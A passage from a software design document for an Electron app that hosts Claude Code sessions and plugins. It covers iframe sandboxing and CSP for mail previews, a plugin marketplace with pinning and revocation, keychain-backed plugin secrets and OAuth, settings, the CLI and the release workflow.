`<iframe sandbox="allow-popups">`: no other `allow-*` token, so no script (inline, handlers, `javascript:` URLs and a
meta refresh are refused by the browser), an opaque origin (nothing inside can reach the page, its port to the host or
any storage), no forms and no navigation of other frames; popups stay sandboxed (no `allow-popups-to-escape-sandbox`)
and main never makes one. The document is a `srcdoc`,
which Chromium gives the parent's policy container, so the page's header CSP (`default-src 'none'`, images only
from the plugin's own files and `data:`, `frame-src 'none'`, no connect) holds inside it, and the reviewer writes a
meta CSP as the head's first child, before any of the mail: `default-src 'none'; style-src 'unsafe-inline'; img-src
data:; font-src data:; form-action 'none'; base-uri 'none'`; both are enforced (the effective font-src is none: the
header policy allows only the plugin's files). A custom protocol serving the document with a header CSP was the
alternative and is weaker here: the header would be its only policy, main would hold and serve the mail, and
`frame-src` would have to open for its URL; `frame-src 'none'` does not stop a srcdoc frame (no fetch). Links: a click
cannot be told to the page without script, and a plain link would navigate the frame (refused by the page's
`frame-src`, leaving an error page), so every link gets `target="_blank"`: the click asks Chromium for a popup, the one
signal that leaves the frame, and it reaches the shell window's window-open handler (`main/windows/mail-frame-links.ts`,
installed by `create-window.ts`). Main denies every window, always; when the asking frame is the reviewer's mail frame
(an `about:srcdoc` child of `cc-plugin://cockpit.reviewer/overlay/review.html`, itself a child of the shell page,
read from `webContents.focusedFrame`: Electron's details name no frame, and a `cc-plugin:` page sends no referrer) it
also hands the URL to the system browser after ctx.openExternal's checks (`checkWebUrl` with the plugin rules: http and
https only, so `javascript:`, which arrives as `about:blank`, `file:`, `data:`, `mailto:` and app schemes are refused;
no user:pass@; 2048 chars; 3 links in 10 s per window). Chromium asks only with user activation (a real click or
Enter), and the frame has no script to ask otherwise. For that popup to be possible at all, sandbox flags adding up
down the tree, a plugin overlay's frame (`PluginFrame`'s `allowPopups`, overlays only, not panels or slots) and
`pluginCsp`'s `sandbox` carry `allow-popups`; any other page's popup is denied as a window as before, and no other
frame's request opens anything. Residual: the focused frame is not the requester itself, so a page with its own
activation that asked for a popup while the focus sat in a mail frame would have its http(s) URL opened under the same
checks (it could open one through its own ctx.openExternal anyway). The page's own Links list opens the same links
through the reviewer's `open-link` check (the caller's own links only, http(s) only, `ctx.openExternal`). Main's
`will-frame-navigate` rule stands as a further layer. The caller's sanitizer (the Gmail plugin's original mode: no script, url() but data: images, `@import`,
`expression`, `behavior`, `-moz-binding`, fixed or sticky positioning) is the second wall, not the one relied on.
`test/e2e/reviewer-original.spec.ts` hands the frame a breakout attempt with no sanitizer in front and records every
request and console line of the app.

The editor
(`cockpit.editor`, design in `docs/design-editor.md`) provides `editor` v1: files as page tabs edited with CodeMirror 6,
language servers, merge with Claude's writes, Ask Claude, quick chat and `ccc edit`, with app settings
`autosaveIdleSeconds`, `autosaveOnBlur`, `servers`, `quickChatModel`, `quickChatEffort`, `microPath` and `colorscheme`; micro is needed only
for "Open in micro" and ripgrep for quick open and find in files (each missing tool is named with its install command). Files a session
edits outside its project stay in the built-in viewer: plugins only receive project-relative paths. The sessions plugin
(`cockpit.sessions`, §3 "Claude status UI") is the Claude status view that left the renderer in 0.10: the Sessions panel and the
top bar's `sessions-strip` slot, with the `access` declaration for the other windows' tabs and the app setting `filesShown`;
turned off, the window keeps its tab dots, `ccc sessions` and notifications and draws neither.

*Overlays and reloads*: when a plugin reloads, is disabled, updated, uninstalled or its host stops, main closes that
plugin's open overlays and `result` resolves as dismissed in the old copy; the new copy starts clean.

**Lifecycle**: install = clone the git URL at a tag into `<data>/plugins/<id>@<version>/`,
validate manifest and `api` → enable per project → activate on window open, deactivate on close
(with timeout) → on host crash, restart with backoff; affected panels show "plugin stopped:
Restart". A linked dev folder is watched; a change reloads that plugin in every open host (`dev-watch.ts`). The watcher
ignores `node_modules`, `.git` and any nested folder that has its own `plugin.json`: that is another plugin
with its own link and watcher, so editing it reloads only it (if linked) and editing the parent reloads only the
parent. Plugin files without a manifest of their own, such as a `test/` folder, still reload the parent.
Enabling, disabling, linking or unlinking a plugin restarts the project's whole host, not a dev edit.
`ccc plugin new` writes into a new folder or one that holds other files (a nested plugin inside another, or a
parent around a nested one) and refuses only when a file it would write already exists, naming those files.

### Marketplace

A browsable list of plugins in Settings > Plugins, one page for the installed plugins and the listings (design-next
§6.3): cards with a preview, name, author, version, repo as plain text, description and state, 20 per page, a
case-insensitive substring search over name, id, author and description (no regex), and filters Installed / Available /
Updates and category (`plugin-list-model.ts`); "Add plugin…" holds the git URL install and Link folder, and index
management is the folded section at the bottom. There is no server: the index is one static
`index.json` that anyone can host, and the default one lives in the repo `BronOS/cc-cockpit-marketplace`
(fetched from `raw.githubusercontent.com`). That repo does not exist until it is created; until then the
default fetch fails and the page shows the error. The template for it is `marketplace/` in this repo.

- **Untrusted input.** Every byte of an index is untrusted: `parseMarketplaceIndex` (`src/shared/marketplace.ts`)
  caps the size and each field, refuses `git@`, non-https and non-ASCII repos (a `file:` repo only from a `file:` index),
  drops duplicate ids, and refuses the whole index on a bad body or unknown `schema` (the last good cache is kept).
- **Fetch.** The app refreshes at every launch (no staleness check), fetching every configured index, every index recorded
  on an installed plugin, and always the default index (removing it only hides its plugins; it cannot be turned off).
  While it runs, a 15-minute timer refetches any of those over an hour old or whose last fetch failed. Redirects are
  refused, so the default index's repo must never be renamed or transferred: installed copies would keep their cache and a fetch error.
  The Plugins page refetches when an index is stale or failed (Refresh forces it), and adding or removing an index fetches. The cache is read first, so an offline start still lists plugins and still enforces
  revocations. The page touches the network only through that fetch and the lazy preview fetch below. The repo of an entry is shown as plain text, not a link.
- **Category.** An entry may name one of `integrations productivity ai developer appearance other`; the app reads an unknown or absent
  one as `other`, the index CI refuses an unknown one. The page's category filter uses it.
- **Preview.** A plugin repo may hold a `preview.png` at its root (PNG, ≤ 512 KiB, 640×400 to 1600×1000, 1280×800
  recommended, not animated, a regular file). The index CI checks it and publishes it as `previews/<id>/<commit>.png`
  beside `index.json`, writing `preview: { sha256 }` on the entry; a missing preview is a warning until the date in
  `marketplace/preview-policy.json` (`requiredFrom`, `null` = warning only), then a refusal. The app fetches the image
  lazily (`settings.marketplacePreview`) from the index's own folder only, no redirect, ≤ 512 KiB, checks the sha256 and
  the PNG signature and caches it under `<data>/marketplace/previews/`; the page shows the bytes from a `blob:` URL
  (`img-src blob:`). A malformed `preview` drops the field, not the entry. With none, the card shows the name's initial.
  An installed git or folder plugin's own `preview.png` is shown through `cc-plugin://`.
- **Update all.** A button on the Plugins page while at least one marketplace-installed plugin has a newer listed version
  from its recorded index. One confirmation lists each plugin's current and new version, repo and commit; on Confirm main
  (`settings.marketplaceUpdateAll`, `SettingsService.updateAllMarketplace`) runs the same checked update per plugin, one at
  a time (pin from main's state, `expect` from the prompt, revocation and repo-change rules, asked again in the installer's
  queue), and answers with the failures and their reasons; a later failure rolls nothing back. Linked, git-URL and revoked
  plugins are never in it (a revoked plugin's move to a safe version stays on its own card); main refuses such an item
  even when asked, and a malformed or duplicated list (or more than 100 items) updates nothing.
- **Pinning.** An entry pins a tag and the full commit. Install and update clone the tag, read `rev-parse HEAD` in
  staging and refuse when it differs from the commit (a moved tag), or when id or version differ from the entry.
  The UI sends the repo and commit it showed (`expect`); main refuses when the entry changed meanwhile.
  The commit and the index it came from are recorded in the install record (`commit`, `marketplace`).
- **"Listed" is not "reviewed".** The app checks shape and refuses a pin mismatch at install; the official index's CI also checks that an entry
  matches its repo and a person reviews and merges a new listing, but nobody audits the code. An added index may have no CI,
  so there "listed" only means the index names it. A plugin runs with full access, so install, update and move-to-safe-version always ask for confirmation.
- **Revocation.** `revoked.json` lists bad commits. The authority is the default index plus the index a plugin
  was installed from (even if it was later removed from the list). A plugin whose recorded commit is revoked is
  disabled and shown as revoked, enforced where the installer hands a plugin out (list and get), so no host gets one
  however its state became ok; the way out is moving to a safe version from the plugin's recorded index, or uninstalling
  (the only option when none is listed). There is no override for the default index's revocations; one from another index can be
  sidestepped by reinstalling the commit by git URL or from another index, which changes the authorities. A revocation from any other
  index is shown as a warning and never enforced. Linked plugins and installs with no recorded commit never match.
  A withdrawn revocation restores the plugin; a failed fetch keeps what was enforced. It takes effect only at a
  successful fetch, not on a first offline run with no cache, and it cannot undo what the plugin already ran.
  An authority with no usable copy answers "unknown", and an install or update then goes ahead: a known exception, since
  refusing would block every install until the default repo exists and answers, and a first run with no network has
  nothing to clone either. A recorded revocation is withdrawn by a good copy of the index that issued it with no matching row, whatever the other authority's state; an issuer with no usable copy cannot have it lifted.
- **Repo changes.** `app.json` `pluginRepos` remembers the last repo per plugin id. Installing an id from a different
  repo through the Marketplace, or with no recorded repo while a project still has the id on, disables it in all projects, on disk, once the clone passed its checks and before the plugin is recorded; when that write fails nothing is installed (a git URL install records the repo but does not disable) and the view reports `repoChangedFrom`. The repo itself is written to disk at the same point, and an install whose write fails is refused; an uninstall first corrects a record that disagrees with the installed plugin, best effort: a write that fails is logged and the uninstall goes on, since it is the way out of a bad plugin. The index repo never auto-merges a `repo` change.
- **Settings.** `marketplaces` in app settings is the list of index URLs (https, or `file:`); it replaces the default list, so the
  default index is listed only if the array contains it (it is still fetched and still enforces revocations).
  `CC_COCKPIT_MARKETPLACE_URLS` overrides it in a test run only (`CC_COCKPIT_TEST=1`, unpackaged app). Index repo CI (`marketplace/.github/workflows`) validates entries, lets an owner (numeric
  GitHub id) publish a new version by PR without a human, and publishes `index.json` with a token. A bad entry on main keeps its last published listing and fails the run without holding up `index.json`, since revocations travel in the same file; only a bad `revoked.json` stops the publish.

## 6. Plugin sign-ins and secrets, settings, projects, CLI

There are no named accounts and no Accounts page: a plugin that needs a sign-in brings its own UI
and flow (its panels or overlays, or a secret field in its settings form; not a settings page of
its own). (Named accounts were removed in 2026-10; an old `accounts.json` in the data dir is
ignored and can be deleted by hand.) Core keeps only what main alone can do:

- **`ctx.secrets`**: `get(key)`, `set(key, value)`, `delete(key)`, `keys()` over a small
  keychain-backed store per plugin (Electron `safeStorage` exists only in main; the plugin host
  is a `utilityProcess` and cannot reach it). On Linux, Electron picks its keyring backend from
  `XDG_CURRENT_DESKTOP` and falls back to `basic_text` on a desktop it does not know (Hyprland, sway, i3),
  which the store refuses even when gnome-keyring or KeePassXC owns `org.freedesktop.secrets`. So before
  `ready`, `main/index.ts` asks `choosePasswordStore` (`src/main/secrets/password-store.ts`) and appends
  `--password-store=gnome-libsecret` when the desktop is not one Electron maps to a keyring, the user passed
  no `--password-store` of their own and the Secret Service name has an owner on the session bus (a
  `dbus-send ... NameHasOwner` call, argv only, bounded; any failure means no switch). With no keyring the
  error names the fix: start and unlock a Secret Service keyring, or launch with
  `--password-store=gnome-libsecret` (`kwallet6` on KDE 6). There is still no plaintext fallback.
  The backend name and `isAsyncEncryptionAvailable` are not trusted alone: with a forced
  `--password-store` and no keyring behind it, Electron 45 reports both as fine and encrypts with
  Chromium's hard-coded key, tagging the ciphertext `v10`. On Linux the store encrypts a probe and
  accepts only `v11` (a key from the keyring), on the probe and on every value it returns.
  App-wide per plugin id; a plugin that wants
  per-project sign-ins names its keys itself (`google:work`) and lets the project pick one
  through a normal project setting. Keys match `^[A-Za-z0-9][A-Za-z0-9._:-]{0,127}$`, values are
  at most 64 KiB, at most 100 keys per plugin. The prefix `setting:` is reserved for secret
  settings fields (below): plugins are refused `set` / `delete` on it, `keys()` hides those keys,
  and they do not count toward the 100. `set` rejects when the OS cannot encrypt: plaintext is
  never stored. Uninstalling a plugin deletes its secrets (credentials should not outlive the
  plugin, unlike per-project plugin data), and forgetting a project drops every plugin's
  `setting:project:<projectId>:*` keys.
- **Secret settings field**: a top-level string property with `"format": "secret"` in a plugin's
  settings schema. A token-style sign-in is one password field in the plugin's own settings
  form. The value is stored encrypted under `setting:app:<field>` or
  `setting:project:<projectId>:<field>` (a project field's global value is `setting:projectDefault:<field>`),
  never in the settings files, and never reaches a
  renderer: the form shows "Set" / "Not set" with Replace and Clear. The plugin host receives the
  plaintext in `ctx.settings`. An unset secret, even a required one, does not mark the plugin's
  settings invalid or disable the plugin: `ctx.settings` just lacks the field and the form shows
  "Not set". The format is refused anywhere but a top-level string property (nested, `items`,
  `allOf`/`anyOf`/`oneOf`, `$ref`), with a `default`, or with any keyword but `type`, `format`,
  `title`, `description` and `$comment` (the value is not validated). A root
  `allOf`/`anyOf`/`oneOf`/`not`/`if`/`then`/`else`/`dependencies` may not name a secret field: it
  would act on values checked without it. A schema with a secret field holds no reference or
  identity keyword at all (`$ref`, `$dynamicRef`, `$recursiveRef`, `$anchor`, `$dynamicAnchor`,
  `$recursiveAnchor`, `$id`), anywhere: ajv and the form resolve references differently, and main
  must see the same secret fields as both. Known limitation: a plugin update or dev
  reload that drops a secret field or makes it plain leaves its encrypted `setting:` value in
  `secrets.json` (unused) until the plugin is uninstalled or, for a project field, the project is
  forgotten; a field that becomes secret leaves its old plain value in the settings file (unused)
  until that form is saved again.
- **`ctx.oauth`**: optional helper wrapping the loopback + PKCE code. `authorize(spec)` opens
  the system browser, catches the loopback redirect and exchanges the code; `refresh(spec,
  refreshToken)` gets a fresh access token. Both answer `{ accessToken, refreshToken, expiresAt,
  scope? }`, `scope` being the granted scopes when the provider sends them (the person may untick
  one on the consent page). `spec` is `{ authUrl, tokenUrl, clientId,
  clientSecret?, scopes }`; both URLs must be https. One `authorize` per plugin at a time (a new one cancels the pending one: a provider error page
  never redirects, so the user can retry at once) and 5 a
  minute, counted per plugin per project (the limit lives in the project's host API, not
  app-wide). Each call belongs to the plugin's ctx that made it: when that ctx is disposed, for
  any reason (deactivate, unload or reload, a failed or timed-out `activate`, the host
  stopping), the call rejects at once, main aborts it (loopback closed, token request dropped)
  and tokens never reach the disposed copy; the window closing or the host stopping aborts every
  pending one too. At most 4 `refresh` calls per plugin in flight.
  Storing the tokens is the plugin's job (`ctx.secrets`).
- **CLI-style login** (`gh auth login`) needs nothing new: the plugin opens a terminal overlay
  with `ctx.overlay.open` and checks the result with `ctx.exec`.
- **Sharing one sign-in between features** is done by one plugin with several panels (a "Google"
  plugin with mail, calendar and drive panels), not by core.

**Trust boundary**: one plugin host serves every plugin of a project window. Main knows which
host (so which project) asks; the plugin id in a request comes from the payload and is only
checked to be one of this host's plugins. Plugins enabled together in any one project therefore
share a host and can read each other's whole store, which is app-wide: every sign-in, the
`setting:app:*` values and this project's `setting:project:*` values (main refuses a read of
another project's, which only that project's host has a reason to see). That is no worse than
what they can already do with `ctx.exec` as the user. Main enforces only which plugins a host may
name, not which plugin is asking; installed plugins are trusted code.

**Settings** open as an overlay:

- Projects: list, open, relink a moved folder, remove.
- Plugins: one page of cards for the installed plugins and the configured indexes' listings (paging, search,
  filters, categories, previews), install or update from a listing, Update all, "Add plugin…" (git URL install, link
  a local folder), update to a newer tag, uninstall, app-wide settings form, and the folded index management (add or
  remove an index, refresh); see §5 Marketplace. A plugin's gear opens its global page: the app form, the global values of
  its project fields and its html page (Global values and project overrides, below). A row still names a problem with a
  service the plugin uses.
- This project: the project's colour (below, Project colour), enable plugins, each enabled plugin's project settings
  (every top-level field under "Use global" or an override), panel zones, the project's commands in the new-tab menu (§3
  Custom commands), and the Services group, this project's picks (a service with several providers, the open-file plugin,
  and one row per slot type with a candidate: "Plugin drawing the agenda slot", with "None").
- General: what a tab does when its process exits (close when it ends normally, or keep; §3 Exit);
  whether a project that opens empty gets a Claude tab (§3 First tab); whether closing a running tab
  asks first (§3 Close); side panels, Claude sessions, the Discuss prompt (`app.json` › `discussPrompt`, text appended to every Discuss with Claude message; a project's `discussPrompt` overrides it, `''` switching it off there; design-next §3.5), notifications, the app-wide commands in the
  new-tab menu (an editable list: add, edit, remove, move up / down; §3 Custom commands), the
  command line install and updates.
- Appearance: theme; the window background (transparent project windows, opacity, blur;
  §4 Window background); which end of a tab its × sits at (§3 Close); the terminal font (a family
  dropdown: bundled, installed, Custom…), with a preview and Reset to defaults (§4 Terminal font).
- Keybindings: the list with overrides (the new-tab menu entries included, §3 Custom commands ›
  Keys for entries).

**Global values and project overrides** (design-next §5.2). A plugin's `settings.app` fields are app-wide by meaning and
edited only on its global page (Plugins, the card's gear). Its `settings.project` fields also have a **global value** on
that page, and This Project shows each with "Use global" (the default) or an override. `ctx.settings.project[field]` is the
project's override, else the global value, else the schema default; only top-level fields are overridden (an object field
whole), and the schema validates the merged object, so a save that would make any open project's effective values invalid is
refused with that project named. Storage: the global values are `app.json` › `pluginProjectDefaults[pluginId]`
(main-owned, like `ctx.appStorage`), an override stays in the project record, and "use global" is the key being absent. A
secret project field's global value is the secret `setting:projectDefault:<field>` (a third reserved form under `setting:`,
next to `setting:app:` and `setting:project:<projectId>:`), an override `setting:project:<projectId>:<field>`; the host gets
the effective plaintext, and a secret override cleared goes back to the global value. `ctx.onSettingsChange` fires in every
project whose effective values changed, so a global edit reaches each project that uses global. At first start a stored
project value equal to the schema default is dropped (it becomes "use global"; the global value starts as the default, so
nothing changes) and every other value stays an override. `ccc plugin config` reads the three scopes and sets `--scope global`
(a project field's global value) or `--scope project` (an override); `--use-global <key>` drops an override.

Plugin forms are rendered from the manifest's JSON Schema, plus an optional html page (below). A panel
never holds a settings form: the app draws a gear in the header of every panel whose plugin has settings
(`PanelInfo.settings`, `settingsGearOf` in `src/shared/settings-gear.ts`), after the plugin's actions and before
the "…". It opens Settings > This Project at the plugin when it has project settings (a `project` schema or a
page with the `project` scope), else the plugin's global page under Plugins (an `app` schema or a page with the
`app` scope); the plugin's header action with the `settings` icon is then redundant. For what a form cannot hold, a plugin may
add an html page with `contributes.settings.page` (`{ entry, scopes }`, scopes `app` and/or `project`),
shown under the form; its backend is `ctx.settingsPage.onOpen` in the window's host. The page has no
settings API of its own (the plugin stores what it edits via `ctx.appStorage` / `ctx.storage`) and never
receives a secret value. One page of a plugin is open at a time; a plugin not enabled in the project has
no backend there, so the page shows an enable hint.
Besides `"format": "secret"` (§6) the form knows two more formats. `"multiline"`: a string drawn as
a growing text area, allowed anywhere in the schema. It is a hint to the form only (main's ajv does
not validate formats), so it needs no check in main. `"sound"`: a notification sound picker, the
app's "Sound" dropdown (`renderer/settings/sound-options.tsx`, shared with General) with
"App default" (stored as `""`) first and ▶ Play (which plays at once, even with "Notification sounds"
off: it is a preview), so a plugin can let the person pick its own sound and pass the value to
`ctx.notify(text, { sound })` (§5 Notifications). Allowed anywhere, but main checks the field
(`soundFieldProblems`, `main/plugins/validate.ts`): exactly `"type": "string"`, no keyword but `type`,
`format`, `title`, `description`, `default`, `$comment` (an `enum` or a `maxLength` would fight the
picker), and a `default` of `""` or a built-in id (`builtin:chime`, `builtin:bell`, `builtin:ping`,
`builtin:pop`, `builtin:two-tone`, `builtin:marimba`), never a system file, which differs per machine.
A stored value is not checked against the app's sounds: main does that at every ring, so any string is
harmless. The picker shows an id it does not list as "Missing sound file" (a system id) or "Unknown
sound". An app without the format (0.9.4) draws a text input and ignores `ctx.notify`'s options.

**Projects**: File › Open Folder or `<app> open <path>`; an already-open folder focuses its
window. The project picker (recent projects + Open Folder…) appears by itself when no project
window is left, and on request from an open one: the top strip's "+" or File › Open Project…
(no default key: none existed, and a new chord could take one Claude or a plugin uses). The
renderer asks main (`projects.showPicker`, project windows only); there is only ever one picker,
so asking again focuses it, and it re-reads the recent list when it gains the focus. Picking a
project there opens its window, or focuses it when it is already open; either way the picker
closes. Opened from a project window (the "+", the menu item while one is focused) the picker is a
**modal child of that window** (`parent` + `modal`; a sheet on macOS): the window takes no focus or
input until the picker closes. Main picks the parent from its own window table (the IPC sender's
window, or the focused window for the menu), never from an id a renderer names. With no calling
window (start with nothing to restore, the last window closed, the Dock) it is a standalone
window. A modal picker offers Cancel and Esc (`projects.closePicker`, refused for a standalone one,
whose close button is the app's quit decision); every way of closing it returns focus to the
parent. If the parent window closes first, a standalone picker replaces its sheet. An already open
picker is only focused, whichever window asks. The record (path, settings, layout, tabs, window bounds) lives in
`<data>/projects/<id>.json`. A missing folder at open → relink or forget. Forgetting a project
also drops its plugins' secret project settings (§6 `ctx.secrets`).

**Project colour**: a mark to tell project windows apart (`src/shared/project-color.ts`). None
by default; one of eight palette colours like Finder tags (`red`, `orange`, `yellow`, `green`,
`teal`, `blue`, `purple`, `grey`), or a custom `#rrggbb`. Stored as the record's `color`
(lowercase hex); the file is user-writable, so the registry reads anything else as none.
Settings › This project › Colour sets it (`settings.projectColorSet`, a project route: always the
sender's own project; the picker cannot set one). Main checks it strictly (a palette name or exactly
`#` plus six hex digits, a character loop, no regex) and refuses anything else with the reason.
A palette colour is a theme token, `--cc-project-<name>`, defined per built-in theme to read on
its bars (a plugin theme inherits the missing ones from the built-in of its kind); a custom hex
is drawn as-is in every theme. It shows as a 3px line along the window's top edge (absolutely
placed over the top bar: no layout shift, the traffic lights and the full-screen collapse
untouched), a 10 % tint of the top bar (in a see-through window the tint goes into the bar
colour before the glass alpha, so the bar stays one translucent layer), and a dot by the
project's name: its own title-bar chip and the picker's rows (other windows' strips are the
`cockpit.sessions` plugin's: `SessionSummary.project.color`, read again with the next session change).
A change is live in core: main sends the project's window `project.updated` (its summary, as
`window.info` gives it) and tells an open picker `projects.changed` (it reads the list again). Settings
› Projects does not show the colour.

**Window bounds**: each project window reopens at its last size and place. The record's `bounds`
holds the normal x/y/width/height plus `maximized` / `fullScreen` (set only when true); it is
saved on move, resize, maximise and full-screen changes (debounced by the store) and again on
close, never while minimised. On open it is validated (damaged → the default 1280×800, centred;
a half position → OS-centred) and fitted to the connected displays: a window overlapping no
display by 64 px (a monitor unplugged) is clamped onto the nearest one, shrunk to its work area.
A maximised or full-screen window is created at its normal bounds and switched once shown, so
un-maximising lands there. New projects and the picker keep the default sizes
(`src/main/windows/window-bounds.ts`).

**CLI** (`<app> …` over the socket; exits 0 silently when the app is not running):

| Command | Used by |
|---|---|
| `open <path>` | user, scripts |
| `hook <event>` | the app's Claude hooks (internal) |
| `session note "…"`, `session steps 3/5` | Claude or a skill inside a Claude tab: extra lines on its status entry |
| `overlay --terminal -- argv…` / `--url U` / `--html F` | anyone; waits and prints the result |
| `notify "…"` | anyone |
| `sessions --json` | scripts: current Claude status |
| `guide [topic]`, `<command> --help` | Claude or a person: bundled docs; works with the app closed |
| `guide types` | the SDK types (`src/sdk/types.ts`, bundled with the CLI by a `?raw` import); works with the app closed |
| `plugin config <id> [--json]` / `plugin config <id> [--scope app\|global\|project] key=value…` / `plugin config <id> --use-global key…` | the plugin's settings (one `scope key = JSON` line per top-level field, a secret only `set` / `not set`) or a save through the Settings form's own path (`settings.pluginSettingsSave`: the same schema check, then `ctx.onSettingsChange`); a value is JSON if it parses, else text; the scope is the one whose schema declares the key (both: `--scope` needed); `global` is the global value of a project field, `project` an override, `--use-global` drops an override; a secret field is refused, a person sets it in Settings |
| `panel show <plugin>/<panel>` | reveals the panel in the caller's project window (unhidden, opened, its zone expanded: what `ctx.panels.show` does); refused for an unknown or not enabled plugin, an undeclared panel, or a project with no open window |
| `plugin new <dir>` / `link <dir>` / `unlink <id>` / `list` / `logs <id> [--follow]` | the plugin dev loop; `new` and `logs` are local, `link` asks the person to confirm in a native dialog (Deny is the default); the dialog rate limit is per window and counts only requests that reach a dialog; linking an already-linked folder (same id and path) only enables it in the calling project after the confirm; the manifest is re-checked against the inspected id, so a swap between dialog and link is refused |
| `<name> …` | a command a plugin declared in `contributes.cli`; main routes it to the owning plugin of the caller's project (30 s limit, 256 KiB each for stdin, stdout and stderr); `CliCall.tabId` is the caller's Claude tab, from its session token only (`caller.kind === 'session'`), never from args; `ccc help` lists them inside a tab |

A plugin command never waits without a bound. A plugin that is reloading or still starting is waited for
inside the same 30 s (`HostManager.waitCliReady`), and the command then runs in the new copy; if it is not
active by then, or the limit passes, the answer is exit 124 (`CLI_TIMEOUT_CODE`, also `timeout(1)`'s). A call
already running in the old copy when the reload starts ends with exit 1. The client adds its own bounds: a reply
timer of 35 s (`CLI_REPLY_TIMEOUT_MS`) and a hard deadline of 40 s over the whole call
(`CLI_CLIENT_DEADLINE_MS`, a backstop for whatever the round trip fails to settle), each exit 124. Stdin is read
only for a command declared `stdin: true` (with `stdinDash`, only for a `-` argument) and only when it is not a terminal; if it is not closed within 40 s
(`STDIN_READ_TIMEOUT_MS`, an open pipe a tool runner leaves attached) the command prints the reason and exits 124.
`plugin config` with values, like `overlay` and `plugin link`, has no 10 s reply timer: it waits behind the plugin's settings-save
queue (a form save may sit at a keychain prompt) and for a host the change restarts. Its edits are merged into
the stored values inside that queue, so overlapping calls setting different keys both land.

Inside a tab of any kind or a terminal overlay, the token (`APP_TAB_TOKEN` and `CC_COCKPIT_SOCK`,
the same variables for both kinds; tabs also get `APP_TAB_ID`) selects that window; outside,
`--project <path>` does. A window token (shell tab, command tab, terminal overlay; §2) is taken by exactly
the commands a `--project` caller may use (`open`, `notify`, `overlay`, `sessions`, plugin
commands, `plugin link|unlink|list`) plus the plugin list behind `ccc help`
(`WINDOW_TOKEN_COMMANDS`, `src/shared/protocol.ts`); `hook`, `statusline` and `session note`/`steps` need a
Claude tab's session token. A `ccc hook` or `ccc statusline` with a window token still exits 0 and records nothing.

## 7. Stack, errors, testing

**Stack**: TypeScript, Electron, `electron-vite`; `xterm.js` (fit, web-links, unicode11
addons) + `node-pty`; React for the shell UI; `@rjsf` for JSON-Schema forms; `electron-builder`
for packaging. Phase 1 builds mac and Linux; socket and PTY sit behind one interface so named
pipes and ConPTY can follow for Windows.

**Repo layout**:

```
src/main/        windows, pty, session registry, socket + CLI server, store, secrets, oauth, plugin install
src/host/        plugin host: loader, ctx implementation, scheduler, exec
src/renderer/    shell UI: zones, tabs, overlay stack, top strip, settings
src/sdk/         plugin types + panel.js (published for plugin authors)
src/cli/         the `<app>` CLI (small Node script talking to the socket)
plugins/hello/   reference plugin exercising every contribution point
test/            unit + e2e, fake `claude`
```

**Errors**: a plugin throwing in `activate` or a scheduled job is logged and shows ⚠ on its
icon (error in the tooltip), never takes down the window. Host crash → restart with backoff. A
broken manifest or settings failing the schema → that plugin is disabled with the reason on the
settings page. Hook delivery failures are dropped silently.

**Testing**: vitest for logic without a window (hook → status reducer, send-text gate and
queue, manifest/settings validation, layout state, restore). Playwright on Electron with a fake
`claude` script that emits hook events and reads stdin: open a project, open a tab, status
reaches the tab dot and the cockpit.sessions strip, the hello plugin's panel sends text, text is queued while busy, an overlay
returns a result.

### Distribution

A `v*` tag runs `.github/workflows/release.yml`: it checks the tag equals `v` + the `package.json` version
(`scripts/check-release-tag.mjs`), runs `ci.yml`, builds the arm64 dmg on macOS and the AppImage and deb on Linux, then
creates a draft GitHub Release with a `SHA256SUMS` file. Only the last job has a write token and it checks out no code.
Publishing the draft by hand runs `publish-cask.yml`, which takes the newest published stable release (not the one that
triggered it: GitHub drops a pending run when a newer one queues, so a late older release could otherwise cost the newest
its update), verifies its dmg against `SHA256SUMS`, renders the cask (`scripts/render-cask.mjs`) and pushes it to
`BronOS/homebrew-tap` with the `TAP_TOKEN` secret. A prerelease never reaches the tap.
electron-builder never publishes (`publish: null`, guarded by `packaging-config.test.ts`). There is no auto-updater: the app
checks `releases/latest` (`main/updates/update-check.ts`) and shows a notice, since replacing the app under running
sessions would restart them. Builds are unsigned (Mac: ad-hoc). The `ccc` reply carries `appVersion` so the CLI can warn on a
mismatch.

To cut a release: run `npm test` and `npm run test:e2e` (CI does not run e2e; on Linux only `window-bounds.spec.ts:40`
and `:62` may fail), check that the `TAP_TOKEN` secret is still valid and that the tap has a `main` branch, bump the version
in `package.json`, commit, tag `vX.Y.Z` and push the tag, try the draft's files on a Mac and a Linux machine, then publish
the draft. On a failed run, delete the draft and the tag and tag again.

After publishing, confirm that `publish-cask` went green and that `brew update && brew info BronOS/tap/cc-cockpit` shows the
version. It runs once the release is public, so if it fails the update notice is already out while the cask stays on the
old version; re-running it picks up the newest release. An older release published late changes nothing there, and the run
never moves the cask to an older version than the tap has.

The packed app must have no world-writable file: `scripts/after-pack.cjs` clears those bits, because Electron's own files can
carry them, and the release workflow stops if any remain.

The first-launch text in the README and the cask caveats (`scripts/render-cask.mjs`) comes from the v0.1.0 run on a Mac: macOS
asks once to allow the app. Check it still holds when the signing setup or the macOS floor changes.

## 8. Open points for the plan

All decided in phase 1:

- CLI binary name: `ccc`. Data dir: Electron's `userData`, overridable with `CC_COCKPIT_DATA_DIR`.
- Keybindings: Cmd-based, mac-first (on Linux Cmd = Ctrl), e.g. Cmd+T new Claude tab,
  Cmd+Shift+T shell tab, Cmd+W close tab, Cmd+B / Cmd+J / Cmd+Shift+B toggle zones, Cmd+, settings,
  Cmd+Shift+P palette, Cmd+Shift+W close the top overlay, Ctrl+Tab / Ctrl+Shift+Tab switch tabs in
  recent order (held: an overlay lists them; Ctrl on every platform), Cmd+Shift+F toggle the current
  tab's flag. All editable in Settings.
- Hooks: `PreToolUse` on every tool (`*`); `PostToolUse` only for `Edit|Write|MultiEdit|NotebookEdit` and the
  dialog tools `AskUserQuestion|ExitPlanMode` (§3 Status per tab).
  All hooks are synchronous, so arrival order equals event order. No hook fires when a permission
  dialog is answered (and `PostToolUse` only when the tool ends), so an answer key typed into a
  needs-permission tab is what moves it back to working; widening the `PostToolUse` matcher would
  not cover a long-running approved tool and would cost ~90 ms per tool call.
- Idle is not sendable: text is delivered only while a session is waiting for input. Since the
  redesign, SessionStart with source startup, resume or clear means waiting, not idle (the plan's
  reason, the trust dialog still being up after SessionStart, does not hold in claude 2.1.318:
  that dialog and the MCP approval come before the hook), after a one-second settle window.

### Implementation notes (differences from the sections above)

- Send origin and takeover: every queued text has an `origin`, `plugin` (`ctx.sessions.send`) or `core` (Discuss, the test
  hook); `SessionRegistry.send` has no default. Once a tab is `typed`, a plugin send rejects ("the person is typing in this
  tab", the `sends` budget refunded) and the moment it turns true the tab's queued `plugin` texts are dropped (logged, no
